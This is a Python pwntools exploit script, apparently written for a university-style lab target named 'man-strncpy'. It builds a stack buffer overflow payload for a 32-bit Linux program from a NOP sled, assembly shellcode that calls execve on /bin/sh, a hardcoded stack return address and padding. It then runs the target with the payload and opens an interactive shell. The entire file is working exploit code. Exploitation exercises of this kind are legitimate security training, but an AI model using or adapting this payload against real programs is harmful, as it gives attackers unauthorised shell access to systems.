#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''
bufstart = 0xffffd9dc
payload = b'\x90'*48
payload += asm(shellcode)
payload += b'\x90'*(292-len(payload))
payload += p32(0xdeadbeef)# fake EBP
payload += p32(bufstart)# fake EBP
payload += p32(bufstart)# fake EBP
payload += p32(bufstart)# fake EBP
payload += p32(bufstart)# fake EBP
payload += b'\x90'*(511-len(payload)) # padding to fill buffer
print(f"[*] Payload (execve /bin/sh): ")
print(payload)
print(f"[*] Size = {len(payload)} ({hex(len(payload))})")
print(f"[*] Shellcode is only = {len(asm(shellcode))} ({hex(len(asm(shellcode)))})")

import os 
env = dict(os.environ)
env = {}
#p = process(['/home/lab03/jmp-to-stack/target', payload], env=env)
#gdb.attach(p, gdbscript='init-pwndbg')
p = process(['/home/lab03/man-strncpy/target', payload, f'517'], env=env)
#p.sendline(payload)
p.interactive()
